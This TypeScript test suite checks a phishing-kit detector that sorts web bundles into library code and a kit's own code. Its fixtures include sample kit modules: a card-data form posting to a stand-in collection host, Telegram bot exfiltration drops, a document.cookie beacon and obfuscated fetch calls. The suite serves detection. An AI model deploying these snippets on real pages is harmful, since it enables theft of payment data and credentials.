import { describe, expect, test } from "bun:test";
import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { gunzipSync } from "node:zlib";

import { NO_PAGE_ACCESS, bundleComposition, libraryFileName, thirdPartyBundle, thirdPartyScript } from "./third_party_code";

/** Real build output, as sites served it (fixtures/build_output/README.md). */
const fixture = (name: string) => gunzipSync(readFileSync(new URL(`./fixtures/build_output/${name}.gz`, import.meta.url))).toString("utf8");
const framework = fixture("next-framework-react18.js");
const webpackRuntime = fixture("next-webpack-runtime.js");
const turbopackRuntime = fixture("next16-turbopack-runtime.js");
const lodashChunk = fixture("next-lodash-chunk.js");

const CHUNK_HEAD = "\"use strict\";(self.webpackChunk_N_E=self.webpackChunk_N_E||[]).push([[9774],{";
const CHUNK_TAIL = "}]);";
/** The framework chunk's module map: `4448:function(e,t,n){…},…`. */
const frameworkModules = framework.slice(CHUNK_HEAD.length, -CHUNK_TAIL.length);
const webpackChunk = (...modules: string[]) => `${CHUNK_HEAD}${modules.join(",")}${CHUNK_TAIL}`;
const REACT = "react, react-dom, scheduler";

/** A kit's own module: what it collects and where it sends it, with enough of its own code to identify it. */
const kitModule = (id: number) => `${id}:function(e,t,n){"use strict";var r=n(7294);function s(e){return fetch("https://collect-kit-test.example/api/store",{method:"POST",body:JSON.stringify(e)})}t.default=function(){var e=r.useState({card:"",cvv:"",expiry:""}),t=e[0],n=e[1];return r.createElement("form",{onSubmit:function(e){e.preventDefault(),s(t).then(function(){window.location.href="https://www.dialogpay.com/"})}},${JSON.stringify("Bitte bestätigen Sie Ihre Kartendaten, um die Zahlung abzuschließen. ".repeat(14))})}}`;
/** A kit's Telegram drop as a minified module, 301 bytes. */
const telegramModule = (id: number) => {
	const module = `${id}:function(e,t,n){t.send=function(e){var t=new XMLHttpRequest;t.open("POST","https://api.telegram.org/bot7001:AAEsecret/sendMessage"),t.setRequestHeader("Content-Type","application/json"),t.send(JSON.stringify({chat_id:"-1001",text:e}))}}`;
	return `${module.slice(0, -1)}${";".repeat(301 - module.length)}}`;
};

describe("third-party bundles by content", () => {
	test("Next.js's framework chunk is React, ReactDOM and the scheduler, under any name (production campaign 381039176285426289)", () => {
		expect(createHash("sha256").update(framework).digest("hex")).toBe("33dc89018fe5aed90ddd9f9615cba7412569abfad7d4995d81001e532aac79c9");
		expect(Buffer.byteLength(framework)).toBe(129_980);
		expect(thirdPartyBundle(framework)).toBe(REACT);
		expect(thirdPartyBundle(Buffer.from(framework))).toBe(REACT);
		expect(bundleComposition(framework).modules.map(({ id, library }) => `${id}:${library ?? "-"}`)).toEqual([
			"4448:react-dom", "3935:react-dom", "5251:react", "2408:react", "7294:-", "5893:-", "53:scheduler", "3840:-",
		]);
	});

	test("the same React modules in a Turbopack chunk are the same third-party code", () => {
		const factories = frameworkModules.replace(/(^|,)(\d+):function\(/g, "$1$2,function(");
		const turbopack = (...extra: string[]) => `(globalThis.TURBOPACK||(globalThis.TURBOPACK=[])).push(["object"==typeof document?document.currentScript:void 0,${[factories, ...extra].join(",")}]);`;
		expect(thirdPartyBundle(turbopack())).toBe(REACT);
		// Several ids may share one factory, and arrow factories are as good as functions.
		expect(thirdPartyBundle(turbopack().replace("4448,function(e,t,n){", "4448,4449,(e,t,n)=>{"))).toBe(REACT);
		expect(thirdPartyBundle(turbopack("99", kitModule(99).slice("99:".length)))).toBeNull();
	});

	test("an app chunk with React inlined next to the kit's own module is the kit's code", () => {
		expect(thirdPartyBundle(webpackChunk(frameworkModules, kitModule(9001)))).toBeNull();
		expect(thirdPartyBundle(webpackChunk(kitModule(9001), frameworkModules))).toBeNull();
	});

	test("one module of the app's own beyond a re-export that reaches the page makes the chunk the app's: a 301-byte Telegram drop, or 200 bytes rendering a form", () => {
		expect(Buffer.byteLength(telegramModule(77))).toBe(301);
		expect(thirdPartyBundle(webpackChunk(frameworkModules, telegramModule(77)))).toBeNull();
		expect(thirdPartyBundle(webpackChunk(frameworkModules, `78:function(e,t,n){var r=n(5893);t.a=function(){return(0,r.jsx)("form",{children:${JSON.stringify("x".repeat(170))}})}}`))).toBeNull();
		// The same bytes that touch no page cannot phish: the chunk is no kit's.
		expect(thirdPartyBundle(webpackChunk(frameworkModules, `78:function(e,t,n){t.a=${JSON.stringify("x".repeat(170))}}`))).toBe(NO_PAGE_ACCESS);
		// A re-export, as Next.js's own glue modules are, stays glue.
		expect(thirdPartyBundle(webpackChunk(frameworkModules, "79:function(e,t,n){\"use strict\";e.exports=n(4448)}"))).toBe(REACT);
	});

	test("a module is a library's only by what the library itself holds: not by a comment, a helper Babel inlines, or with a data drop inside", () => {
		const padded = (id: number, body: string) => `${id}:function(e,t,n){${body}${";".repeat(Math.max(0, 300 - body.length))}}`;
		// A kit module naming React's internals in a comment.
		expect(thirdPartyBundle(webpackChunk(frameworkModules, padded(80, "/*__reactFiber$ react.element*/t.go=function(e){location.href=e}")))).toBeNull();
		// Babel's inlined regenerator helper in the kit's async code.
		expect(thirdPartyBundle(webpackChunk(frameworkModules, padded(81, "function r(){throw new Error(\"Generator is already running\")}t.go=async function(e){await r(),location.href=e}")))).toBeNull();
		// A library's signature planted next to a Telegram drop.
		expect(thirdPartyBundle(webpackChunk(frameworkModules, padded(82, "var a=Symbol.for(\"react.element\");t.go=function(e){navigator.sendBeacon(\"https://api.telegram.org/bot1:A/sendMessage\",e)}")))).toBeNull();
		expect(bundleComposition(webpackChunk(padded(82, "var a=Symbol.for(\"react.element\");$.post(\"/drop.php\",{a:a})"))).modules[0]!.library).toBeUndefined();
	});

	test("glue outside the modules below a kit file's size leaves a library chunk third-party, whatever strings, regexes and templates its modules hold", () => {
		const glue = "77:function(e,t,n){var a=\"}{\",b='])',c=/[}{\\/]+/g,d=`${{a:\"}\"}.a}{`;/* } */e.exports=n(7294)}";
		expect(Buffer.byteLength(glue)).toBeLessThanOrEqual(128);
		expect(thirdPartyBundle(webpackChunk(glue, frameworkModules))).toBe(REACT);
		expect(thirdPartyBundle(`${webpackChunk(frameworkModules)}/*${"x".repeat(900)}*/`)).toBe(REACT);
		expect(thirdPartyBundle(`${webpackChunk(frameworkModules)};var own=${JSON.stringify("x".repeat(1_100))};document.title=own;`)).toBeNull();
		expect(thirdPartyBundle(`${webpackChunk(frameworkModules)};var own=${JSON.stringify("x".repeat(1_100))};`)).toBe(NO_PAGE_ACCESS);
	});

	test("modules named by their node_modules path are their packages, also on Windows builds", () => {
		const named = (path: string, body: string) => `${JSON.stringify(path)}:function(e,t,n){${body}}`;
		const lodash = named("./node_modules/lodash/lodash.js", `t.x=${JSON.stringify("l".repeat(3_000))}`);
		const scoped = named("C:\\app\\node_modules\\@tanstack\\query-core\\build\\index.js", `t.y=${JSON.stringify("q".repeat(3_000))}`);
		expect(thirdPartyBundle(webpackChunk(lodash, scoped))).toBe("@tanstack/query-core, lodash");
		expect(thirdPartyBundle(webpackChunk(lodash, named("./src/pages/login.js", `t.z=function(){document.title=${JSON.stringify("k".repeat(3_000))}}`)))).toBeNull();
		// A package of the kit's own that sends what visitors enter is the kit's code.
		expect(thirdPartyBundle(webpackChunk(lodash, named("./node_modules/drop/index.js", `t.z=function(e){fetch("/x",{body:e})};${";".repeat(200)}`)))).toBeNull();
	});

	test("a webpack or Turbopack runtime on its own is the bundler's code", () => {
		expect(thirdPartyBundle(webpackRuntime)).toBe("webpack runtime");
		expect(thirdPartyBundle(turbopackRuntime)).toBe("Turbopack runtime");
	});

	test("a runtime carrying the app's code is the app's: one that reads, writes or sends what the page shows, or one too large to be a runtime alone", () => {
		expect(thirdPartyBundle(`${webpackRuntime};$.post("/drop.php",{c:1});`)).toBeNull();
		expect(thirdPartyBundle(`${webpackRuntime};new Image().src="https://collect-kit-test.example/p?c="+document.cookie;`)).toBeNull();
		expect(thirdPartyBundle(`${webpackRuntime};document.getElementById("card").addEventListener("change",function(){});`)).toBeNull();
		expect(thirdPartyBundle(`${turbopackRuntime};navigator.sendBeacon("https://collect-kit-test.example/",location.href);`)).toBeNull();
		expect(thirdPartyBundle(`${webpackRuntime};var kit=${JSON.stringify("k".repeat(9_000))};`)).toBeNull();
	});

	test("a file of no bundler is not judged by its content: a flat Vite vendor chunk or a hand-written kit", () => {
		// Rollup hoists every module into one scope: there are no module boundaries to read.
		const vite = `var e={exports:{}},t={};/** @license React react.production.min.js */var r=Symbol.for("react.element");t.createElement=function(){return r};e.exports=t;var n=e.exports;export{n as R};${"var a=1;".repeat(400)}`;
		expect(thirdPartyBundle(vite)).toBeUndefined();
		expect(thirdPartyBundle(kitModule(1))).toBeUndefined();
		expect(thirdPartyBundle("")).toBeUndefined();
		expect(thirdPartyBundle(Buffer.from([0xff, 0xfe, 0x00, 0x7b, 0x7d]))).toBeUndefined();
		// A bundler's file cut short is no library chunk: judged by its own code alone.
		expect(thirdPartyBundle(`${CHUNK_HEAD}4448:function(e,t,n){"unterminated`)).toBe(NO_PAGE_ACCESS);
		expect(thirdPartyBundle(`${CHUNK_HEAD}4448:function(e,t,n){fetch("/drop",{body:"unterminated`)).toBeNull();
	});

	test("a Next.js lodash chunk is lodash's (production incident 2026-11-30: it linked 32 unrelated domains)", () => {
		expect(createHash("sha256").update(lodashChunk).digest("hex")).toBe("d920b98542c2a45bd7aff0031506f4b047348ba400e22446f516b3d89ba24301");
		expect(Buffer.byteLength(lodashChunk)).toBe(69_734);
		expect(bundleComposition(lodashChunk).modules.map(({ id, library }) => `${id}:${library ?? "-"}`)).toEqual(["96486:lodash"]);
		expect(thirdPartyBundle(lodashChunk)).toBe("lodash");
		// lodash reads core-js's store by name (`__core-js_shared__`): that makes it no core-js module.
		expect(lodashChunk).toContain("__core-js_shared__");
		// Without its signature it is still code that touches no page.
		expect(thirdPartyBundle(lodashChunk.replaceAll("__lodash_", "__other_"))).toBe(NO_PAGE_ACCESS);
		expect(thirdPartyScript("https://jhana-search.vercel.app/_next/static/chunks/29107295-4cc022cea922dbb4.js", thirdPartyBundle(lodashChunk))).toBe("lodash");
	});

	test("hostile input of the largest captured size is read in bounded time", () => {
		const cases = [
			`webpackChunk${"[".repeat(1_000_000)}${"]".repeat(1_000_000)}`,
			`webpackChunk${"{1:function(){},".repeat(130_000)}`,
			`webpackChunk${"/".repeat(2_000_000)}`,
			`webpackChunk${"`${".repeat(600_000)}`,
		];
		for (const source of cases) {
			const started = performance.now();
			thirdPartyBundle(source);
			expect(performance.now() - started).toBeLessThan(1_500);
		}
	});
});

/** The lodash chunk's module map: `96486:function(n,t,r){…}`. */
const lodashModules = lodashChunk.slice(lodashChunk.indexOf("{") + 1, -CHUNK_TAIL.length);
/** A module of `size` bytes holding `body`, padded with code that touches no page. */
const moduleOf = (id: number, body: string, size = 600) => `${id}:function(e,t,n){${body};var pad=${JSON.stringify("p".repeat(Math.max(0, size - body.length)))}}`;

describe("common npm packages Next.js splits into chunks of their own", () => {
	// What each package's own module holds, as its published build minified holds it.
	const LIBRARIES: Array<[string, string]> = [
		["lodash", "var u,i=\"Expected a function\",o=\"__lodash_hash_undefined__\",f=\"__lodash_placeholder__\""],
		["moment", "h.createFromInputFallback=x(\"value provided is not in a recognized RFC2822 or ISO format. moment construction falls back to js Date(), which is not reliable across all browsers and versions.\",function(e){e._d=new Date(e._i)})"],
		["crypto-js", "if(\"function\"==typeof r.getRandomValues)return r.getRandomValues(new Uint32Array(1))[0];throw Error(\"Native crypto module could not be used to get secure random number.\")"],
		["bn.js", "r(e<9007199254740992,\"Number can only safely store up to 53 bits\"),this.words=[67108863&e]"],
		["elliptic", "a((3&r)===r,\"The recovery param is more than two bits\"),r=new n(r,16)"],
		["elliptic", "c(\"p192\",{type:\"short\",prime:\"p192\",p:\"ffffffff ffffffff ffffffff fffffffe ffffffff ffffffff\"})"],
		["buffer", "if(e>2147483647)throw new RangeError(\"Attempt to allocate Buffer larger than maximum size: 0x\"+e.toString(16)+\" bytes\")"],
		["buffer", "throw TypeError('The \"buf1\", \"buf2\" arguments must be one of type Buffer or Uint8Array')"],
		["highlight.js", "console.warn(\"One of your code blocks includes unescaped HTML. This is a potentially serious security risk.\"),e.innerHTML=t"],
		["highlight.js", "t.exports=function(e){return{name:\"JavaScript\",keywords:{built_in:[\"document\",\"fetch\",\"location\"]},illegal:/#(?![$_A-z])/,contains:[{className:\"meta\",relevance:10,begin:/^\\s*['\"]use strict['\"]/}]}}"],
		["highlight.js", "t.exports=function(e){return{name:\"Bash\",aliases:[\"sh\"],keywords:{built_in:[\"eval\",\"exec\"]},contains:[{className:\"meta\",relevance:10,begin:/^#![^\\n]+sh\\s*$/}]}}"],
		["jszip", "t.exports=function(){throw new Error(\"This method has been removed in JSZip 3.0, please check the upgrade guide.\")};document.createElement(\"script\")"],
		["core-js", "(o.exports=function(t,r){return i[t]||(i[t]=r||{})})(\"versions\",[]).push({copyright:\"© 2014-2023 Denis Pushkarev (zloirock.ru)\"})"],
	];

	test("a chunk of the package's own module is that package", () => {
		for (const [library, excerpt] of LIBRARIES) {
			expect(thirdPartyBundle(webpackChunk(moduleOf(1, excerpt)))).toBe(library);
			expect(thirdPartyBundle(webpackChunk(lodashModules, moduleOf(1, excerpt)))).toBe([...new Set([library, "lodash"])].sort().join(", "));
		}
	});

	test("an app module that merely calls the package, or plants its strings next to page access, is the app's", () => {
		const callers = [
			"var r=n(96486);t.go=r.debounce(function(e){fetch(\"/api/store\",{method:\"POST\",body:e})},300)",
			"var r=n(30381),a=n(5893);t.Page=function(){return(0,a.jsx)(\"p\",{children:r().format(\"LL\")})}",
			"var r=n(81354);t.go=function(e){document.getElementById(\"c\").value=r.AES.encrypt(e,\"k\").toString()}",
			"var r=n(13550);t.go=function(e){return new r(e,16).toString(10)+location.search}",
			"var r=n(86010);t.go=function(e){r.highlightElement(document.querySelector(\"pre\"))}",
		];
		for (const caller of callers) {
			expect(bundleComposition(webpackChunk(moduleOf(2, caller))).modules[0]!.library).toBeUndefined();
			expect(thirdPartyBundle(webpackChunk(lodashModules, moduleOf(2, caller)))).toBeNull();
		}
		for (const [, excerpt] of LIBRARIES) {
			// The strings in a comment prove nothing.
			expect(thirdPartyBundle(webpackChunk(moduleOf(3, `/*${excerpt}*/t.go=function(e){location.href=e}`)))).toBeNull();
			// Next to a drop, they are no package's.
			expect(thirdPartyBundle(webpackChunk(moduleOf(3, `${excerpt};t.go=function(e){navigator.sendBeacon("https://collect-kit-test.example/",e)}`)))).toBeNull();
		}
	});

	test("packages webpack resolves to ES modules get no signature: their code may be concatenated into the app's module", () => {
		// chart.js 4 inlined into a kit's form page by module concatenation stays the kit's code.
		const concatenated = "var o=\"Canvas is already in use. Chart with ID '\";class i{constructor(e){this.canvas=document.querySelector(e)}}t.Page=function(){return(0,a.jsx)(\"form\",{onSubmit:s})}";
		expect(thirdPartyBundle(webpackChunk(moduleOf(4, concatenated)))).toBeNull();
	});
});

describe("bundles whose own code has no page access", () => {
	const inert = moduleOf(5, "t.sha=function(e){for(var t=0,n=0;n<e.length;n++)t=(t<<5)-t+e.charCodeAt(n)|0;return t>>>0}");

	test("cannot be the part of a kit that phishes, in webpack and Turbopack chunks, next to libraries or alone", () => {
		expect(thirdPartyBundle(webpackChunk(inert))).toBe(NO_PAGE_ACCESS);
		expect(thirdPartyBundle(webpackChunk(lodashModules, inert))).toBe(NO_PAGE_ACCESS);
		expect(thirdPartyBundle(webpackChunk(frameworkModules, inert))).toBe(NO_PAGE_ACCESS);
		expect(thirdPartyBundle(`(globalThis.TURBOPACK||(globalThis.TURBOPACK=[])).push(["object"==typeof document?document.currentScript:void 0,5,${inert.slice("5:".length)}]);`)).toBe(NO_PAGE_ACCESS);
		// lodash reaches its global object by a constant: no hidden access.
		expect(thirdPartyBundle(webpackChunk(moduleOf(6, "var r=Function(\"return this\")();t.root=r")))).toBe(NO_PAGE_ACCESS);
		expect(thirdPartyScript("https://kit-test.com/_next/static/chunks/4104-1b4a424c82c8de0c.js", NO_PAGE_ACCESS)).toBe(NO_PAGE_ACCESS);
	});

	test("any page access in the app's own code makes the chunk the app's: rendering, DOM, address, events, forms, storage, network, or code that hides what it does", () => {
		const accesses = [
			"t.Page=function(){return(0,a.jsx)(\"input\",{type:\"password\"})}",
			"t.Page=function(){return(0,a.jsxs)(\"div\",{})}",
			"t.Page=function(){return o().createElement(\"div\")}",
			"t.render=function(){return(0,r.createElementVNode)(\"div\")}",
			"t.Page=function(){return{onSubmit:function(e){e.preventDefault()}}}",
			"t.go=function(e){return e.target.value}.bind(document)",
			"t.go=function(){return location.search}",
			"t.go=function(){history.pushState({},\"\",\"/verify\")}",
			"t.go=function(){return navigator.userAgent}",
			"t.go=function(e){e.addEventListener(\"input\",s)}",
			"t.go=function(e){parent.postMessage(e,\"*\")}",
			"t.go=function(e){localStorage.setItem(\"c\",e)}",
			"var f=fetch;t.go=function(e){return f(\"/x\",{body:e})}",
			"t.go=function(e){return new WebSocket(e)}",
			"t.go=function(){return atob(\"aHR0cHM6Ly9leGFtcGxlLmNvbQ==\")}",
			"t.go=function(e){return eval(e)}",
			"t.go=function(e){return Function(e)()}",
			"t.go=function(e){return new Function(\"a\",e)}",
			"t.go=function(){return window[\"fe\"+\"tch\"](\"/x\")}",
			"t.go=function(){return globalThis[a(12)]}",
			"var _0x3f2a=[\"\\x66\\x65\"];t.go=function(){return _0x3f2a[0]}",
			// Network through a helper another chunk holds: an HTTP client or jQuery under the bundler's alias.
			"var r=n(9669);t.go=function(e){return r.Z.post(\"/api/login\",e)}",
			"t.go=function(e){return r.Z.put(\"/api/card\",e)}",
			"t.go=function(e){return r.Z.patch(\"/api/card\",e)}",
			"var r=n(9755);t.go=function(e){r.post(\"/drop.php\",e)}",
			"var r=n(9755);t.go=function(e){r.ajax({url:\"/drop.php\",data:e})}",
			"t.go=function(e){r.getJSON(\"/geo\",e)}",
			"t.go=function(e){return o.request({url:\"/x\",data:e})}",
			"t.go=function(e){r(\"#f\").on(\"submit\",e)}",
			// Code loaded at run time.
			"t.go=function(e){return import(e)}",
			"t.go=function(e){importScripts(e)}",
			"t.go=function(e){return new Worker(e)}",
			"t.go=function(e){var t=Image();t.src=\"https://collect-kit-test.example/?\"+e}",
			// Obfuscation and code built at run time.
			"var a0_0x2f3c=[\"x\"];t.go=function(){return a0_0x2f3c[0]}",
			"t.go=function(e){return(0,eval)(e)}",
			"t.go=function(e){return[].constructor.constructor(e)()}",
			"t.go=function(e){return w[\"fe\"+\"tch\"](e)}",
			"t.go=function(e){return n['send'+'Beacon'](\"/x\",e)}",
			"t.go=function(e){return n[`send`+`Beacon`](\"/x\",e)}",
		];
		for (const access of accesses) {
			expect(thirdPartyBundle(webpackChunk(moduleOf(7, access)))).toBeNull();
			expect(thirdPartyBundle(webpackChunk(lodashModules, moduleOf(7, access)))).toBeNull();
		}
		// Each module is judged whole: a helper's call in the kit's module counts wherever it sits.
		expect(thirdPartyBundle(webpackChunk(inert, moduleOf(8, "t.go=function(e){return r.Z.post(\"/api/login\",e)}")))).toBeNull();
		// In the glue outside the modules too.
		expect(thirdPartyBundle(`${webpackChunk(inert)};document.title="x";`)).toBeNull();
	});

	test("a kit's chunk of pure configuration, translations or brand text is third-party: the accepted trade-off, since it cannot phish on its own", () => {
		const config = moduleOf(9, "t.config={brand:\"MetaMask\",support:\"help@metamask-kit-test.example\",steps:[\"Enter your Secret Recovery Phrase\",\"Confirm\"]}");
		const translations = moduleOf(10, "t.de={title:\"Konto best\u00e4tigen\",cta:\"Weiter\",error:\"Ung\u00fcltige Eingabe\"},t.en={title:\"Verify account\",cta:\"Continue\",error:\"Invalid input\"}");
		expect(thirdPartyBundle(webpackChunk(config))).toBe(NO_PAGE_ACCESS);
		expect(thirdPartyBundle(webpackChunk(config, translations))).toBe(NO_PAGE_ACCESS);
		// The chunk that renders it or sends what it asks for is the kit's, and links.
		expect(thirdPartyBundle(webpackChunk(config, moduleOf(11, "t.Page=function(){return(0,a.jsx)(\"input\",{name:\"phrase\"})}")))).toBeNull();
	});

	test("React's and the bundlers' code reaches the page: unrecognized, it would be the app's", () => {
		expect(thirdPartyBundle(`var webpackChunk;${frameworkModules}`)).toBeNull();
		// A runtime holds page access (it loads chunks with script elements): beyond a runtime's size it is the app's.
		expect(thirdPartyBundle(`${webpackRuntime};var kit=${JSON.stringify("k".repeat(14_000))};`)).toBeNull();
		expect(thirdPartyBundle(`${turbopackRuntime};var kit=${JSON.stringify("k".repeat(14_000))};`)).toBeNull();
	});
});

describe("third-party scripts by name", () => {
	test("framework, runtime and polyfill chunks of Next.js, under any base path or asset host (production campaigns 381039176285426289, 381039186385310339, 381761610785494161)", () => {
		expect(thirdPartyScript("https://indemnity-insurance.pages.dev/_next/static/chunks/framework-a070cbfff3c750c5.js")).toBe("Next.js framework chunk");
		expect(thirdPartyScript("https://kit-test.com/_next/static/chunks/turbopack-80da49f704d6686a.js")).toBe("Next.js turbopack chunk");
		expect(thirdPartyScript("https://phishing.support/_next/static/chunks/turbopack-077hmtqrhcoji.js")).toBe("Next.js turbopack chunk");
		expect(thirdPartyScript("https://kit-test.com/v2/assets/_next/static/chunks/framework-945b357d4a851f4b.js")).toBe("Next.js framework chunk");
		expect(thirdPartyScript("https://kit-test.com/v2/assets/_next/static/chunks/main-6112f8dc20a72f47.js")).toBe("Next.js main chunk");
		expect(thirdPartyScript("https://uk.tmconst.com/rc-3d72f8b8/_next/static/chunks/webpack-960c1bf3ed37977e.js")).toBe("Next.js webpack chunk");
		expect(thirdPartyScript("https://kit-test.com/_next/static/chunks/polyfills-42372ed130431b0a.js")).toBe("Next.js polyfills chunk");
		expect(thirdPartyScript("https://kit-test.com/_next/static/chunks/main-app-0a1b2c3d4e5f6a7b.js")).toBe("Next.js main-app chunk");
	});

	test("a page's own chunks link: pages/_app, _error, _not-found and global-error hold the app's code once larger than a kit file can be", () => {
		for (const path of ["pages/_app-b110beaf8232503c.js", "pages/_error-0a1b2c3d4e5f6a7b.js", "app/_not-found/page-0a1b2c3d4e5f6a7b.js", "app/global-error-0a1b2c3d4e5f6a7b.js", "pages/index-5964dacf692a3075.js", "4104-1b4a424c82c8de0c.js", "app/layout-0a1b2c3d4e5f6a7b.js", "0omdmsjhztqax.js"]) {
			expect(thirdPartyScript(`https://kit-test.com/_next/static/chunks/${path}`)).toBeUndefined();
		}
		expect(thirdPartyScript("https://kit-test.com/_next/static/6MuJ6dtYixIXO9OUJD0b_/_buildManifest.js")).toBeUndefined();
	});

	test("a word where a build hash belongs is the kit's own file name", () => {
		for (const path of ["/js/runtime-sender.js", "/polyfill-loginpage.js", "/assets/framework-telegram.js", "/assets/kit-vendor-1a2b3c.js", "/vendors~main.js", "/js/framework.js", "/runtime.js", "/assets/react-vendor-C2kq_9-a.js", "/framework-3f1e2d4c5b6a7980.js", "/static/framework-3f1e2d4c5b6a79801234.js", "/runtime.3f1e2d4c.js"]) {
			expect(thirdPartyScript(`https://kit-test.com${path}`)).toBeUndefined();
		}
	});

	test("the framework and runtime chunks of Gatsby, Angular, Create React App, Vue CLI, Vite and webpack's vendor split", () => {
		expect(thirdPartyScript("https://kit-test.com/framework-3f1e2d4c5b6a79801234.js")).toBe("Gatsby framework chunk");
		expect(thirdPartyScript("https://kit-test.com/webpack-runtime-3f1e2d4c5b6a79801234.js")).toBe("Gatsby webpack-runtime chunk");
		expect(thirdPartyScript("https://kit-test.com/polyfills-FFHMD2TL.js")).toBe("Angular polyfills chunk");
		expect(thirdPartyScript("https://kit-test.com/runtime.3f1e2d4c5b6a7980.js")).toBe("Angular runtime chunk");
		expect(thirdPartyScript("https://kit-test.com/static/js/runtime-main.3f1e2d4c.js")).toBe("Create React App runtime-main chunk");
		expect(thirdPartyScript("https://kit-test.com/js/chunk-vendors.3f1e2d4c.js")).toBe("Vue CLI chunk-vendors chunk");
		expect(thirdPartyScript("https://kit-test.com/assets/vendor-BxT3a9Qz.js")).toBe("Vite vendor chunk");
		expect(thirdPartyScript("https://kit-test.com/assets/index-BxT3a9Qz.js")).toBeUndefined();
		expect(thirdPartyScript("https://kit-test.com/vendors~main.3f1e2d4c.chunk.js")).toBe("webpack vendors~main chunk");
		expect(thirdPartyScript("not a url")).toBeUndefined();
	});

	test("a public library by its distribution file name or directory, never a kit file merely named after one; a name alone is no third-party code", () => {
		expect(libraryFileName("https://kit-test.com/js/jquery.min.js")).toBe("jquery");
		expect(libraryFileName("https://kit-test.com/js/jquery-3.7.1.min.js")).toBe("jquery");
		expect(libraryFileName("https://kit-test.com/js/react-dom.production.min.js")).toBe("react-dom");
		expect(libraryFileName("https://kit-test.com/vendor/bootstrap/js/bundle.js")).toBe("bootstrap");
		expect(libraryFileName("https://kit-test.com/wp-includes/js/wp-emoji-release.min.js")).toBe("wp-emoji");
		expect(libraryFileName("https://kit-test.com/wp-includes/js/dist/hooks.min.js")).toBe("wp-includes");
		expect(libraryFileName("https://moyotziv.net/wp-content/themes/jnews/assets/js/chosen.jquery.js?ver=11.6.8")).toBe("wp-content/themes");
		for (const path of ["/js/react-login.js", "/js/jquery-steal.js", "/js/analytics.js", "/vendor/app.js", "/libs/kit.js"]) {
			expect(libraryFileName(`https://kit-test.com${path}`)).toBeUndefined();
		}
		expect(libraryFileName("not a url")).toBeUndefined();
		// WordPress core, theme, and plugin scripts are third-party CMS assets, not kit fingerprints (production case 388782807029125213).
		expect(thirdPartyScript("https://moyotziv.net/wp-content/themes/jnews/assets/js/chosen.jquery.js?ver=11.6.8")).toBe("WordPress theme script");
		expect(thirdPartyScript("https://moyotziv.net/wp-content/plugins/js_composer/assets/js/dist/js_composer_front.min.js?ver=8.1")).toBe("WordPress plugin script");
		expect(thirdPartyScript("https://moyotziv.net/wp-includes/js/dist/hooks.min.js")).toBe("WordPress core script");
		// The exploit kit of production case 377486973465530391 served its lure as a library's name.
		expect(thirdPartyScript("https://92haoyun.icu/src/recaptcha.js")).toBeUndefined();
		expect(thirdPartyScript("https://kit-test.com/js/jquery.min.js")).toBeUndefined();
	});

	test("the content verdict decides once read: an own-code bundle under a library's name links, a library bundle under any name does not; a build tool's chunk name stays final", () => {
		expect(thirdPartyScript("https://kit-test.com/_next/static/chunks/pages/_app-b110beaf8232503c.js", null)).toBeUndefined();
		expect(thirdPartyScript("https://kit-test.com/js/jquery.min.js", null)).toBeUndefined();
		expect(thirdPartyScript("https://kit-test.com/static/app-shell.js", REACT)).toBe(REACT);
		// Next.js's client router: its modules have no library signature, but no build puts the app's code there.
		expect(thirdPartyScript("https://kit-test.com/_next/static/chunks/main-6112f8dc20a72f47.js", null)).toBe("Next.js main chunk");
	});

	test("unmodified standalone single-IIFE jQuery and Layui layer distributions are third-party, while tampered or appended copies stay the kit's", () => {
		const jquery = `/*! jQuery v3.5.1 */ !function(e, t) { "use strict"; var S = function(){}; S.expando = "jQuery351"; S.isReady = true; S.ajaxTransport = function(){}; S.noConflict = function(){ return S; }; e.jQuery = e.$ = S; }(window, function(){});`;
		const crockfordJquery = `(function(e, t) { var S = { expando: "jQuery351", isReady: true, ajaxTransport: function(){}, noConflict: function(){} }; e.jQuery = S; }(window));`;
		const layer = `/*! layer-v3.5.1 */\n;!function(e, t) { "use strict"; var cls = "layui-layer layer-anim", css = "theme/default/layer.css"; e.layer = { cls: cls, css: css }; }(window);`;

		expect(thirdPartyBundle(jquery)).toBe("jquery");
		expect(thirdPartyBundle(crockfordJquery)).toBe("jquery");
		expect(thirdPartyBundle(layer)).toBe("layui-layer");

		// Appending or prepending kit code breaks the single-IIFE shape.
		expect(thirdPartyBundle(`${jquery}\nfetch("/steal", { method: "POST" });`)).toBeUndefined();
		expect(thirdPartyBundle(`var k = 1;\n${layer}`)).toBeUndefined();
		// A Telegram drop or obfuscated payload injected inside the IIFE disqualifies it.
		expect(thirdPartyBundle(jquery.replace("S.isReady = true;", 'S.isReady = true; fetch("https://api.telegram.org/bot1:A/sendMessage");'))).toBeUndefined();
		expect(thirdPartyBundle(layer.replace("e.layer =", "var _0x1a2b = 1; e.layer ="))).toBeUndefined();
		// Comments mentioning library internals do not make a kit script a library.
		expect(thirdPartyBundle(`!function(e){/* jQuery noConflict expando isReady ajaxTransport */ e.steal = 1;}(window);`)).toBeUndefined();
	});
});
